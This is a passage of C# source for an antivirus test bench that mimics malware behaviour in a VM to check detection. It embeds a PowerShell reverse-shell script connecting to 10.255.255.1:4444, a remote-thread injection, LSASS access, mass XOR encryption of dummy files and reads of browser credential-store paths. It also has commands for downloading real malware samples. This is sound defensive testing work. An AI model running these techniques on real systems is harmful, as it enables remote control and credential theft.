using System.ComponentModel;
using System.Diagnostics;
using System.IO.Compression;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;
using Microsoft.Win32;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Rules;
using Rempart.Core.Models;
using Rempart.Core.Services;
using Rempart.Core.Util;

namespace Rempart.LabSim;

/// <summary>
/// Banc d'essai INOFFENSIF de Rempart (à lancer uniquement dans la VM de test).
/// Chaque scénario imite le COMPORTEMENT d'un logiciel malveillant, sans aucune charge malveillante :
/// fichiers bidons, commandes sans effet, threads distants qui n'exécutent que Sleep(0), faux vidage de 1 Ko…
///
///   Rempart.LabSim.exe                 lance tous les scénarios et écrit un rapport
///   Rempart.LabSim.exe bench dossier   mesure la détection statique sur des échantillons que VOUS avez déposés
/// </summary>
internal static class Program
{
    private const int KilledByRempart = unchecked((int)0xC0DE0001);
    private const int CanaryMissing = 10;
    private const int CanaryAccessDenied = 11;
    private const int CanaryTargetExists = 12;
    private const int CanaryIoError = 13;
    private static readonly string BaseDir = AppContext.BaseDirectory.TrimEnd('\\');
    private static readonly string WorkDir = Path.Combine(Path.GetTempPath(), "rempart-lab");
    private static readonly List<(string Id, string Name, string Status, string Detail, double? Seconds)> Results = new();

    /// <summary>Horodatage de la série : le rapport est réécrit après chaque scénario (rien n'est perdu si la série s'interrompt).</summary>
    private static readonly string RunStamp = DateTime.Now.ToString("yyyyMMdd-HHmmss");
    private static readonly DateTime RunStartUtc = DateTime.UtcNow;
    private static string? _driverState;

    /// <summary>Windows a refusé la création du processus : c'est le pilote noyau de Rempart (blocage AVANT démarrage).</summary>
    private sealed class BlockedBeforeLaunchException : Exception
    {
        public BlockedBeforeLaunchException(string file, double seconds) : base("Création refusée : " + file)
        {
            Seconds = seconds;
        }

        public double Seconds { get; }
    }

    /// <summary>Assemble une chaîne à l'exécution (ce binaire ne contient aucun motif sensible d'un seul tenant).</summary>
    internal static string S(params string[] parts) => string.Concat(parts);

    private static int Main(string[] args)
    {
        Console.OutputEncoding = Encoding.UTF8;
        try
        {
            if (args.Length >= 1 && args[0] == "child")
            {
                return Child(args.Skip(1).ToArray());
            }

            if (!IsVirtualMachine() && !args.Contains("--force-host"))
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine("Rempart.LabSim ne s'exécute que dans une machine virtuelle de test (sécurité).");
                Console.ResetColor();
                return 3;
            }

            if (args.Length >= 2 && args[0] == "bench")
            {
                return Bench(args[1]);
            }

            // Faux Internet et gardien du réseau (VM débranchée) : voir FakeInternet.cs et GuardianLab.cs.
            if (args.Length >= 1 && GuardianLab.Command(args) is { } done)
            {
                return done;
            }

            // Ce que chaque virus laisse derrière lui : voir Leftovers.cs.
            if (args.Length >= 1 && Leftovers.Command(args) is { } measured)
            {
                return measured;
            }

            if (args.Length >= 2 && args[0] == "ransom-essai")
            {
                return RansomTrials(args[1]);
            }

            // Labo « vrais virus » (VM isolée) : voir RealSamples.cs et vrais-virus.ps1.
            if (args.Length >= 3 && args[0] == "vv-extraire")
            {
                return RealSamples.Extract(args[1], args[2], Option(args, "--mdp") ?? "infected", int.TryParse(Option(args, "--max"), out int max) ? max : 80);
            }

            if (args.Length >= 2 && args[0] == "vv-telecharger" && Option(args, "--meme-lot") is { } sameLot)
            {
                return RealSamples.DownloadSameLot(args[1], sameLot, Option(args, "--api"), Option(args, "--racine"));
            }

            if (args.Length >= 1 && args[0] == "vv-collecter")
            {
                return RealSamples.Collect(args);
            }

            if (args.Length >= 2 && args[0] == "vv-telecharger")
            {
                return RealSamples.Download(args[1], int.TryParse(Option(args, "--nombre"), out int n) ? n : 60,
                    int.TryParse(Option(args, "--par-famille"), out int pf) ? pf : 3,
                    int.TryParse(Option(args, "--sans-famille"), out int sf) ? sf : 20, Option(args, "--api"), Option(args, "--exclure"),
                    Option(args, "--racine"));
            }

            if (args.Length >= 4 && args[0] == "vv-deposer" && int.TryParse(args[2], out int sample))
            {
                return RealSamples.Deposit(args[1], sample, args[3]);
            }

            return RunAll();
        }
        catch (Exception ex)
        {
            Console.WriteLine("Erreur : " + ex);
            return 1;
        }
    }

    // ================================================================== Exécution des scénarios

    private static int RunAll()
    {
        Directory.CreateDirectory(WorkDir);
        Title("Rempart LabSim — banc d'essai inoffensif");
        if (Process.GetProcessesByName("Rempart.Service").Length == 0)
        {
            Console.WriteLine("Le service Rempart n'est pas démarré dans cette VM : installez-le d'abord (setup-lab.ps1).");
            return 2;
        }

        Console.WriteLine($"Administrateur : {(IsAdmin() ? "oui" : "non (le scénario LSASS sera ignoré)")}");
        _driverState = DriverState();
        Console.WriteLine($"Pilote noyau Rempart : {_driverState}");
        if (ExclusionWarning() is { } warning)
        {
            Console.ForegroundColor = ConsoleColor.Red;
            Console.WriteLine();
            Console.WriteLine("ATTENTION : " + warning);
            Console.ResetColor();
            _driverState += " — ATTENTION : " + warning;
        }

        Console.WriteLine("Pendant la série, ne répondez à AUCUNE alerte de Rempart (le banc d'essai s'en charge).");
        Console.WriteLine($"Rapport (mis à jour après chaque scénario) : {Path.Combine(ResultsDirectory(), $"rapport-{RunStamp}.txt")}");
        Console.WriteLine();

        Run("FICHIER-TEST", "Fichier de test déposé dans Téléchargements", ScenarioTestFile);
        Run("SCRIPT-PIEGE", "Script de shell inversé déposé (jamais exécuté)", ScenarioScriptFile);
        Run("SCRIPT-RAFALE", "Même script déposé pendant une rafale d'écritures", ScenarioScriptDuringBurst);
        Run("ARCHIVE-PIEGEE", "Archive ZIP contenant une menace", ScenarioArchive);
        Run("DOUBLE-EXTENSION", "Faux document « facture.pdf.exe »", ScenarioDoubleExtension);
        Run("USURPATION", "Faux svchost.exe lancé depuis Temp", ScenarioMasquerade);
        Run("POWERSHELL-CACHE", "PowerShell caché + commande encodée", ScenarioEncodedPowerShell);
        Run("AMSI-VBSCRIPT", "Code assemblé en mémoire par VBScript", ScenarioAmsi);
        Run("INJECTION", "Création d'un thread dans un autre processus", ScenarioInjection);
        Run("RANSOMWARE", "Chiffrement en masse de 200 documents bidons", ScenarioRansomware);
        Run("LEURRE", "Modification d'un fichier leurre Rempart", ScenarioCanary);
        Run("VOLEUR-MDP", "Lecture des mots de passe de deux navigateurs", ScenarioStealer);
        Run("LSASS", "Lecture de LSASS puis création d'un vidage", ScenarioLsass);

        int passed = Results.Count(r => r.Status == "RÉUSSI");
        int failed = Results.Count(r => r.Status == "ÉCHEC");
        int skipped = Results.Count(r => r.Status == "IGNORÉ");
        Console.WriteLine();
        Console.ForegroundColor = failed == 0 ? ConsoleColor.Green : ConsoleColor.Yellow;
        Console.WriteLine($"Bilan : {passed} réussi(s), {failed} échec(s), {skipped} ignoré(s) sur {Results.Count} scénarios.");
        Console.ResetColor();
        string report = WriteReport(final: true);
        Console.WriteLine($"Rapport : {report}");
        Console.WriteLine();
        Console.ForegroundColor = ConsoleColor.Cyan;
        Console.WriteLine(string.IsNullOrEmpty(Environment.GetEnvironmentVariable("REMPART_LAB_OUT"))
            ? "Série terminée. Vous pouvez fermer cette fenêtre."
            : "Banc d'essai terminé : la série continue, ne fermez pas cette fenêtre.");
        Console.ResetColor();
        TryDeleteDirectory(WorkDir);
        TryDeleteDirectory(Path.Combine(BaseDir, "enfant"));
        return failed == 0 ? 0 : 1;
    }

    /// <summary>État du pilote noyau (fltmc nécessite les droits administrateur).</summary>
    private static string DriverState()
    {
        try
        {
            var psi = new ProcessStartInfo("fltmc.exe", "filters") { UseShellExecute = false, CreateNoWindow = true, RedirectStandardOutput = true };
            using var p = Process.Start(psi)!;
            string output = p.StandardOutput.ReadToEnd();
            p.WaitForExit(5000);
            string? line = output.Split('\n').FirstOrDefault(l => l.Contains("RempartDrv", StringComparison.OrdinalIgnoreCase));
            return line is null ? "non chargé (protection ETW seule)" : "chargé — " + string.Join(' ', line.Split(' ', StringSplitOptions.RemoveEmptyEntries));
        }
        catch (Exception ex)
        {
            return "état inconnu (" + ex.Message + ")";
        }
    }

    private static void Run(string id, string name, Func<(string Status, string Detail, double? Seconds)> scenario)
    {
        Console.Write($"  {name,-52} ");
        (string Status, string Detail, double? Seconds) outcome;
        DateTime scenarioStart = DateTime.UtcNow;
        try
        {
            outcome = scenario();
        }
        catch (BlockedBeforeLaunchException blocked)
        {
            // « Accès refusé » à la création : refus du pilote noyau… ou arrêt par Rempart si rapide que Windows n'avait pas
            // fini de créer le processus. Le journal de Rempart dit lequel des deux.
            Thread.Sleep(400); // laisse Rempart écrire son journal
            outcome = FindActivity(scenarioStart, "bloqué avant démarrage") is not null
                ? Ok($"bloqué AVANT démarrage par le pilote noyau — {LastThreat()}", blocked.Seconds)
                : Ok($"arrêté pendant sa création — {LastThreat()}", blocked.Seconds);
        }
        catch (Exception ex)
        {
            outcome = ("ÉCHEC", "Erreur du scénario : " + ex.Message, null);
        }

        Console.ForegroundColor = outcome.Status switch
        {
            "RÉUSSI" => ConsoleColor.Green,
            "ÉCHEC" => ConsoleColor.Red,
            _ => ConsoleColor.DarkYellow
        };
        Console.Write(outcome.Status);
        Console.ResetColor();
        Console.WriteLine(outcome.Seconds is double s ? $"  ({s:F2} s) {outcome.Detail}" : $"  {outcome.Detail}");
        Results.Add((id, name, outcome.Status, outcome.Detail, outcome.Seconds));
        try
        {
            WriteReport(final: false);
        }
        catch
        {
            // le rapport final sera retenté en fin de série
        }

        Thread.Sleep(1500); // laisse Rempart terminer sa réponse avant le scénario suivant
    }

    private static (string, string, double?) Ok(string detail, double? seconds = null) => ("RÉUSSI", detail, seconds);

    private static (string, string, double?) Fail(string detail) => ("ÉCHEC", detail, null);

    private static (string, string, double?) Skip(string detail) => ("IGNORÉ", detail, null);

    // ================================================================== Scénarios « fichiers »

    private static string TestSignature() => string.Join("-", "REMPART", "ANTIVIRUS", "TEST", "FILE", "7F3A9C");

    private static (string, string, double?) ExpectDeleted(string path, int timeoutSeconds = 15)
    {
        double? t = WaitFor(() => !File.Exists(path), timeoutSeconds);
        if (t is double seconds)
        {
            return Ok($"neutralisé — {LastThreat()}", seconds);
        }

        TryDelete(path);
        return Fail("le fichier est toujours présent");
    }

    private static (string, string, double?) ScenarioTestFile()
    {
        string path = Path.Combine(Downloads(), $"rempart-lab-test-{Stamp()}.txt");
        File.WriteAllText(path, TestSignature() + Environment.NewLine);
        return ExpectDeleted(path);
    }

    private static string ReverseShellScript() => S("# Simulation Rempart LabSim : ce script n'est jamais exécuté.\r\n",
        "$c = New-Object System.Net.Sockets.TCP", "Client('10.255.255.1',4444);$s = $c.Get", "Stream();",
        "[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){",
        "$d = (New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o = (ie", "x $d 2>&1 | Out-String );}\r\n");

    private static (string, string, double?) ScenarioScriptFile()
    {
        string path = Path.Combine(Downloads(), $"rempart-lab-script-{Stamp()}.ps1");
        File.WriteAllText(path, ReverseShellScript());
        return ExpectDeleted(path);
    }

    /// <summary>
    /// Des dizaines de milliers de petits fichiers bidons créés puis supprimés dans le dossier du banc (hors des zones à
    /// risque, extension sans intérêt) font déborder la surveillance du disque, comme une installation ou un programme qui
    /// noierait Rempart sous les écritures. Le script du scénario précédent est déposé dans Téléchargements en pleine rafale.
    /// Au labo du 11/12, un débordement de ce genre avait laissé passer ce script.
    /// </summary>
    private static (string, string, double?) ScenarioScriptDuringBurst()
    {
        string burstDir = Path.Combine(BaseDir, "rafale");
        Directory.CreateDirectory(burstDir);
        using var stop = new CancellationTokenSource(TimeSpan.FromSeconds(25));
        long operations = 0;
        var writers = Enumerable.Range(0, 4).Select(w => Task.Run(() =>
        {
            byte[] data = new byte[16];
            for (int i = 0; !stop.IsCancellationRequested; i++)
            {
                string file = Path.Combine(burstDir, $"r{w}-{i % 400}.rafale");
                try
                {
                    File.WriteAllBytes(file, data);
                    File.Delete(file);
                    Interlocked.Increment(ref operations);
                }
                catch
                {
                    // fichier momentanément verrouillé : on passe au suivant
                }
            }
        })).ToArray();

        (string, string, double?) outcome;
        try
        {
            Thread.Sleep(1500); // la rafale tourne déjà quand le script arrive
            string path = Path.Combine(Downloads(), $"rempart-lab-rafale-{Stamp()}.ps1");
            File.WriteAllText(path, ReverseShellScript());
            outcome = ExpectDeleted(path);
        }
        finally
        {
            stop.Cancel();
            Task.WaitAll(writers, TimeSpan.FromSeconds(30));
            TryDeleteDirectory(burstDir);
        }

        long done = Interlocked.Read(ref operations);
        return (outcome.Item1, $"{outcome.Item2} — {done:N0} fichiers bidons créés puis supprimés pendant l'essai", outcome.Item3);
    }

    private static (string, string, double?) ScenarioArchive()
    {
        string path = Path.Combine(Downloads(), $"rempart-lab-archive-{Stamp()}.zip");
        using (var zip = ZipFile.Open(path, ZipArchiveMode.Create))
        {
            var entry = zip.CreateEntry("documents/facture.js");
            using var writer = new StreamWriter(entry.Open());
            writer.Write(TestSignature());
        }

        return ExpectDeleted(path);
    }

    private static (string, string, double?) ScenarioDoubleExtension()
    {
        DateTime since = DateTime.UtcNow;
        string name = $"facture-{Stamp()}.pdf.exe";
        string path = Path.Combine(Downloads(), name);
        var bytes = new byte[4096];
        bytes[0] = (byte)'M';
        bytes[1] = (byte)'Z';
        File.WriteAllBytes(path, bytes);
        double? t = WaitFor(() => !File.Exists(path) || FindActivity(since, name) is not null, 15);
        string? hit = FindActivity(since, name);
        TryDelete(path);
        return t is double seconds ? Ok(hit ?? "neutralisé", seconds) : Fail("aucune alerte");
    }

    // ================================================================== Scénarios « processus »

    /// <summary>
    /// Une vraie pause dure. Rempart retient aussi chaque nouveau programme un instant, le temps de l'examiner (8 s au plus) : test du 27/12,
    /// ce bref arrêt était pris pour une pause, et le faux rançongiciel n'avait encore rien fait.
    /// </summary>
    private static (string, string, double?) ExpectProcessStopped(Process p, int timeoutSeconds = 10)
    {
        var sw = Stopwatch.StartNew();
        double? paused = null;
        while (sw.Elapsed.TotalSeconds < timeoutSeconds || paused is not null)
        {
            if (p.HasExited)
            {
                return p.ExitCode == KilledByRempart
                    ? Ok($"processus arrêté — {LastThreat()}", sw.Elapsed.TotalSeconds)
                    : Fail($"le processus s'est terminé seul (code 0x{p.ExitCode:X})");
            }

            if (!IsSuspended(p))
            {
                paused = null;
            }
            else if (sw.Elapsed.TotalSeconds - (paused ??= sw.Elapsed.TotalSeconds) > (paused < 1 ? 9 : 2.5))
            {
                Kill(p);
                return Ok($"processus mis en pause, décision demandée — {LastThreat()}", paused);
            }

            Thread.Sleep(50);
        }

        // Dernière vérification : si le banc d'essai lui-même a été ralenti ou gelé, la réaction a pu avoir lieu entre-temps.
        if (p.HasExited && p.ExitCode == KilledByRempart)
        {
            return Ok($"processus arrêté (constaté en retard) — {LastThreat()}", sw.Elapsed.TotalSeconds);
        }

        Kill(p);
        return Fail("le processus a continué de s'exécuter");
    }

    private static (string, string, double?) ScenarioMasquerade()
    {
        string dir = Path.Combine(WorkDir, "usurpation");
        Directory.CreateDirectory(dir);
        string fake = Path.Combine(dir, "svchost.exe");
        File.Copy(Path.Combine(Environment.SystemDirectory, "timeout.exe"), fake, overwrite: true);
        Thread.Sleep(1500);
        using var p = Start(fake, "/t 60 /nobreak");
        var result = ExpectProcessStopped(p);
        Thread.Sleep(500);
        TryDeleteDirectory(dir);
        return result;
    }

    private static (string, string, double?) ScenarioEncodedPowerShell()
    {
        string encoded = Convert.ToBase64String(Encoding.Unicode.GetBytes("Start-Sleep -Seconds 60"));
        using var p = Start(Path.Combine(Environment.SystemDirectory, @"WindowsPowerShell\v1.0\powershell.exe"),
            $"-NoProfile -WindowStyle Hidden -EncodedCommand {encoded}");
        return ExpectProcessStopped(p);
    }

    private static (string, string, double?) ScenarioAmsi()
    {
        string cscript = Path.Combine(Environment.SystemDirectory, "cscript.exe");
        if (!File.Exists(cscript))
        {
            return Skip("VBScript n'est pas installé sur ce Windows");
        }

        string vbs = Path.Combine(WorkDir, "amsi.vbs");
        File.WriteAllText(vbs, "Dim a\r\na = \"REMPART-ANTI\" & \"VIRUS-TEST-FILE-7F3A9C\"\r\nExecute \"Dim b : b = \"\"\" & a & \"\"\"\"\r\nWScript.Sleep 60000\r\n");
        Thread.Sleep(1500);
        using var p = Start(cscript, $"//nologo \"{vbs}\"");
        var result = ExpectProcessStopped(p);
        TryDelete(vbs);
        return result;
    }

    private static (string, string, double?) ScenarioInjection()
    {
        using var target = Start(Path.Combine(Environment.SystemDirectory, "timeout.exe"), "/t 120 /nobreak");
        Thread.Sleep(4500); // la cible doit être « ancienne » (pas le thread initial d'un processus neuf)
        using var injector = StartChild("inject", target.Id.ToString());
        var result = ExpectProcessStopped(injector, 12);
        Kill(target);
        return result;
    }

    private static (string, string, double?) ScenarioRansomware() => RansomTrial("ransom");

    /// <summary>
    /// Fin du test des vrais virus, dans la VM seulement : un faux rançongiciel renomme ses propres documents bidons, sans rien
    /// chiffrer. Une première fois en ajoutant une extension, une seconde en changeant tout le nom.
    /// </summary>
    private static int RansomTrials(string output)
    {
        if (!IsVirtualMachine())
        {
            return 3; // jamais dans les Documents d'un vrai PC
        }

        var lines = new List<string>();
        foreach (var (mode, label) in new[] { ("ransom-autre-nom", "documents dont tout le nom change"), ("ransom-renomme", "documents renommés « .docx.locked »") })
        {
            string result;
            try
            {
                var (status, detail, seconds) = RansomTrial(mode);
                // Le programme est le même les deux fois : le second essai peut être arrêté parce que le premier l'a fait connaître.
                bool remembered = status == "RÉUSSI" && detail.Contains("Mémoire immunitaire", StringComparison.Ordinal);
                result = $"{(remembered ? "ARRÊTÉ D'AVANCE (reconnu grâce à l'essai précédent, son geste n'a pas été jugé)" : status == "RÉUSSI" ? "ARRÊTÉ" : "PAS ARRÊTÉ")} : {label} : {detail}{(seconds is { } s ? $" ({s:0.0} s)" : "")}";
            }
            catch (Exception ex)
            {
                result = $"PAS FAIT : {label} : {ex.Message}";
            }

            lines.Add(result);
            Console.WriteLine(result);
            File.WriteAllLines(output, lines, new UTF8Encoding(true)); // après chaque essai : le second peut mal finir
        }

        return lines.All(l => l.StartsWith("ARRÊTÉ", StringComparison.Ordinal)) ? 0 : 5;
    }

    private static (string, string, double?) RansomTrial(string mode)
    {
        string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments), "RempartLab-Simulation");
        DiscardDocumentsFolder(dir); // restes d'une série interrompue
        Directory.CreateDirectory(dir);
        const int total = 200;
        var text = string.Concat(Enumerable.Repeat("Document de simulation Rempart LabSim. Contenu sans valeur. ", 60));
        for (int i = 0; i < total; i++)
        {
            File.WriteAllText(Path.Combine(dir, $"document-{i:000}.docx"), text);
        }

        Thread.Sleep(3000);
        using var ransom = StartChild(mode, dir);
        var result = ExpectProcessStopped(ransom, 40);
        Thread.Sleep(500);
        int damaged = Directory.Exists(dir) ? Directory.GetFiles(dir).Count(f => !f.EndsWith(".docx", StringComparison.OrdinalIgnoreCase)) : 0;
        DiscardDocumentsFolder(dir);
        return result.Item1 == "RÉUSSI"
            ? Ok($"{result.Item2} — {damaged}/{total} fichiers touchés avant l'arrêt", result.Item3)
            : Fail($"{result.Item2} — {damaged}/{total} fichiers touchés");
    }

    /// <summary>
    /// Retire un dossier de documents bidons SANS ressembler à un rançongiciel : un seul déplacement du dossier entier vers
    /// le dossier temporaire (hors des dossiers surveillés), puis suppression là-bas. Supprimer 200 documents un par un dans
    /// Documents est, à juste titre, ce que Rempart arrête.
    /// </summary>
    private static void DiscardDocumentsFolder(string dir)
    {
        if (!Directory.Exists(dir))
        {
            return;
        }

        string trash = Path.Combine(WorkDir, "corbeille-" + Guid.NewGuid().ToString("N"));
        try
        {
            Directory.CreateDirectory(WorkDir);
            Directory.Move(dir, trash);
            TryDeleteDirectory(trash);
        }
        catch
        {
            TryDeleteDirectory(dir); // déplacement impossible (autre volume) : dernier recours
        }
    }

    private static (string, string, double?) ScenarioCanary()
    {
        string canary = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments), "!Rempart-Leurre-0001.docx");
        if (!File.Exists(canary))
        {
            return Skip("aucun fichier leurre dans Documents (option désactivée ?)");
        }

        // Reste d'une série interrompue : le renommage échouerait (« fichier déjà existant »).
        TryDelete(canary + ".locked");
        Thread.Sleep(500);

        using var p = StartChild("canary", canary);
        var result = ExpectProcessStopped(p);
        Thread.Sleep(6000); // Rempart recrée le leurre après 5 s
        TryDelete(canary + ".locked");
        if (result.Item1 == "ÉCHEC" && p.HasExited)
        {
            string? why = p.ExitCode switch
            {
                CanaryMissing => "le leurre a disparu avant le test (Rempart le recrée en quelques secondes : relancez la série)",
                CanaryAccessDenied => "renommage du leurre refusé par Windows (Accès contrôlé aux dossiers actif dans la VM ?)",
                CanaryTargetExists => "un reste « .locked » d'une série précédente bloque le renommage",
                CanaryIoError => "fichier leurre verrouillé par un autre programme",
                _ => null
            };
            if (why is not null)
            {
                return Skip("environnement de test : " + why);
            }
        }

        return result;
    }

    /// <summary>Fichier témoin déposé à côté d'un faux coffre : permet de le retirer à coup sûr (sans jamais toucher un vrai coffre).</summary>
    private const string FakeVaultMarker = "rempart-labsim-faux-coffre.txt";

    /// <summary>
    /// Le processus principal n'OUVRE jamais un coffre de mots de passe existant : même une simple vérification d'existence
    /// est une ouverture du fichier, et Rempart arrête (à juste titre) un programme inconnu qui ouvre les coffres de deux
    /// navigateurs. Il CRÉE les faux coffres lui-même (Rempart ne reproche pas à un programme ses propres fichiers) et les
    /// retire à la fin ; seul l'enfant « voleur » les lit, et c'est lui que Rempart doit arrêter.
    /// Plus de robocopy : copier un fichier vers un coffre de navigateur par la ligne de commande est justement ce que
    /// Rempart refuse avant démarrage (Infostealer/CredentialStoreCopy).
    /// </summary>
    private static (string, string, double?) ScenarioStealer()
    {
        string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        string roaming = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        string chromeDir = Path.Combine(local, S("Goo", "gle"), "Chrome", S("User ", "Data"), "Default");
        string firefoxDir = Path.Combine(roaming, "Mozilla", "Firefox", "Profiles", "rempartlab.default");
        string chromeName = S("Login ", "Data");
        string firefoxName = S("logins", ".json");
        bool chromeInstalled = File.Exists(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), S("Goo", "gle"), "Chrome", "Application", "chrome.exe"));

        var placed = new List<FakeVault>();
        // Restes d'une série interrompue : « rempartlab.default » est notre profil ; un coffre Chrome sans Chrome installé aussi.
        PlaceFakeVault(chromeDir, chromeName, placed, ours: !chromeInstalled);
        PlaceFakeVault(firefoxDir, firefoxName, placed, ours: true);

        Thread.Sleep(2000);
        using var p = StartChild("steal", Path.Combine(chromeDir, chromeName), Path.Combine(firefoxDir, firefoxName));
        var result = ExpectProcessStopped(p);
        Thread.Sleep(500);
        foreach (var vault in placed)
        {
            RemoveFakeVault(vault);
        }

        return result;
    }

    /// <summary>Faux coffre déposé : <see cref="CreatedNow"/> = créé par ce processus (il peut donc le supprimer lui-même).</summary>
    private sealed record FakeVault(string Dir, string Name, bool CreatedDir, bool CreatedNow);

    private static bool VaultExists(string dir, string name) =>
        Directory.Exists(dir) && Directory.EnumerateFiles(dir, name).Any(); // énumération du DOSSIER : le coffre n'est pas ouvert

    private static void PlaceFakeVault(string dir, string name, List<FakeVault> placed, bool ours)
    {
        bool dirExisted = Directory.Exists(dir);
        if (VaultExists(dir, name))
        {
            if (File.Exists(Path.Combine(dir, FakeVaultMarker)) || ours)
            {
                File.WriteAllText(Path.Combine(dir, FakeVaultMarker), "Faux coffre Rempart LabSim (reste d'une série interrompue).");
                placed.Add(new FakeVault(dir, name, false, CreatedNow: false));
            }

            return; // vrai coffre : jamais modifié ni supprimé
        }

        Directory.CreateDirectory(dir);
        // CreateNew : le fichier ne peut pas exister (sinon on ouvrirait un vrai coffre apparu entre-temps).
        using (var fs = new FileStream(Path.Combine(dir, name), FileMode.CreateNew, FileAccess.Write, FileShare.Read))
        {
            byte[] text = System.Text.Encoding.UTF8.GetBytes("faux coffre de simulation Rempart LabSim");
            fs.Write(text, 0, text.Length);
        }

        File.WriteAllText(Path.Combine(dir, FakeVaultMarker), "Faux coffre Rempart LabSim : sera retiré à la fin du scénario.");
        placed.Add(new FakeVault(dir, name, !dirExisted, CreatedNow: true));
    }

    private static void RemoveFakeVault(FakeVault vault)
    {
        try
        {
            string file = Path.Combine(vault.Dir, vault.Name);
            if (vault.CreatedNow)
            {
                TryDelete(file); // son propre fichier : Rempart ne le reproche pas
            }
            else
            {
                // Reste d'une série interrompue, créé par un AUTRE processus : un enfant le retire (une ouverture de coffre
                // par le processus principal pourrait le faire arrêter au milieu de la série).
                using var tidy = StartChild("remove-vault", file);
                tidy.WaitForExit(10_000);
            }

            if (!VaultExists(vault.Dir, vault.Name))
            {
                TryDelete(Path.Combine(vault.Dir, FakeVaultMarker));
                if (vault.CreatedDir && Directory.Exists(vault.Dir) && !Directory.EnumerateFileSystemEntries(vault.Dir).Any())
                {
                    Directory.Delete(vault.Dir);
                }
            }
        }
        catch
        {
            // non bloquant : le témoin permettra de le retirer à la prochaine série
        }
    }

    private static (string, string, double?) ScenarioLsass()
    {
        if (!IsAdmin())
        {
            return Skip("nécessite les droits administrateur (lancez lancer-tests.cmd)");
        }

        using var p = StartChild("lsass", Path.Combine(WorkDir, "lsass-simulation.dmp"));
        var sw = Stopwatch.StartNew();
        while (!p.HasExited && sw.Elapsed.TotalSeconds < 2)
        {
            Thread.Sleep(50);
        }

        if (p.HasExited && p.ExitCode == 2)
        {
            return Skip("accès à LSASS refusé par Windows (protection LSA active)");
        }

        return ExpectProcessStopped(p);
    }

    // ================================================================== Comportements enfants (processus séparés)

    private static int Child(string[] args)
    {
        switch (args[0])
        {
            case "inject":
            {
                int pid = int.Parse(args[1]);
                IntPtr h = OpenProcess(0x0002 | 0x0008 | 0x0010 | 0x0020 | 0x0400, false, pid);
                if (h == IntPtr.Zero)
                {
                    return 2;
                }

                // Thread distant qui n'exécute que Sleep(0) : aucun code n'est injecté.
                IntPtr sleep = GetProcAddress(GetModuleHandle("kernel32.dll"), "Sleep");
                IntPtr thread = CreateRemoteThread(h, IntPtr.Zero, 0, sleep, IntPtr.Zero, 0, out _);
                if (thread != IntPtr.Zero)
                {
                    CloseHandle(thread);
                }

                CloseHandle(h);
                Thread.Sleep(60_000);
                return 0;
            }

            case "ransom":
            {
                foreach (string file in Directory.GetFiles(args[1], "*.docx").OrderBy(f => f))
                {
                    byte[] data = File.ReadAllBytes(file);
                    for (int i = 0; i < data.Length; i++)
                    {
                        data[i] ^= 0x5A;
                    }

                    File.WriteAllBytes(file + ".locked", data);
                    File.Delete(file);
                    Thread.Sleep(15);
                }

                Thread.Sleep(60_000);
                return 0;
            }

            case "ransom-renomme":
            case "ransom-autre-nom":
                // Rien n'est chiffré : seuls les noms changent, comme le dernier geste d'un rançongiciel.
                foreach (string file in Directory.GetFiles(args[1], "document-*.docx").OrderBy(f => f))
                {
                    File.Move(file, args[0] == "ransom-renomme" ? file + ".locked" : Path.Combine(args[1], Guid.NewGuid().ToString("N")[..10] + ".q7z1"));
                    Thread.Sleep(30);
                }

                Thread.Sleep(60_000);
                return 0;

            case "canary":
                // Codes de sortie explicites : le banc d'essai principal sait pourquoi l'enfant a échoué.
                try
                {
                    File.Move(args[1], args[1] + ".locked");
                }
                catch (FileNotFoundException)
                {
                    return CanaryMissing;
                }
                catch (UnauthorizedAccessException)
                {
                    return CanaryAccessDenied;
                }
                catch (IOException) when (File.Exists(args[1] + ".locked"))
                {
                    return CanaryTargetExists;
                }
                catch (IOException)
                {
                    return CanaryIoError;
                }

                Thread.Sleep(60_000);
                return 0;

            case "remove-vault":
                // Un seul faux coffre (reste d'une série interrompue), identifié par le témoin posé à côté.
                if (File.Exists(Path.Combine(Path.GetDirectoryName(args[1])!, FakeVaultMarker)))
                {
                    TryDelete(args[1]);
                }

                return 0;

            case "steal":
                foreach (string file in args.Skip(1))
                {
                    using var fs = new FileStream(file, FileMode.Open, FileAccess.Read, FileShare.ReadWrite);
                    fs.ReadByte();
                    Thread.Sleep(400);
                }

                Thread.Sleep(60_000);
                return 0;

            case "lsass":
            {
                var lsass = Process.GetProcessesByName("lsass").FirstOrDefault();
                if (lsass is null)
                {
                    return 2;
                }

                IntPtr h = OpenProcess(0x0400 | 0x0010, false, lsass.Id); // QUERY_INFORMATION | VM_READ, rien n'est lu
                if (h == IntPtr.Zero)
                {
                    return 2;
                }

                Thread.Sleep(700);
                Directory.CreateDirectory(Path.GetDirectoryName(args[1])!);
                File.WriteAllBytes(args[1], new byte[1024]); // faux vidage : 1 Ko de zéros
                CloseHandle(h);
                Thread.Sleep(60_000);
                return 0;
            }
        }

        return 1;
    }

    // ================================================================== Banc d'essai sur échantillons réels (fournis par l'utilisateur)

    private static int Bench(string folder)
    {
        if (!Directory.Exists(folder))
        {
            Console.WriteLine("Dossier introuvable : " + folder);
            return 2;
        }

        Title("Rempart LabSim — détection statique sur vos échantillons");
        var signatures = new SignatureDatabase();
        signatures.LoadDirectory(RempartPaths.Signatures);
        var engine = new ScanEngine(signatures, RuleEngine.LoadDefault(RempartPaths.Rules), new TrustVerifier(), new ExclusionManager(null));
        var options = new ScanOptions { UseCache = false };
        var files = Directory.EnumerateFiles(folder, "*", new EnumerationOptions { RecurseSubdirectories = true, IgnoreInaccessible = true }).ToList();
        var csv = new StringBuilder("fichier;verdict;score;menace\r\n");
        int malicious = 0, suspicious = 0, clean = 0, errors = 0;
        var sw = Stopwatch.StartNew();
        foreach (string file in files)
        {
            var r = engine.ScanFile(file, options);
            if (r.Error is not null)
            {
                errors++;
            }
            else if (r.Verdict == Verdict.Malicious)
            {
                malicious++;
            }
            else if (r.Verdict == Verdict.Suspicious)
            {
                suspicious++;
            }
            else
            {
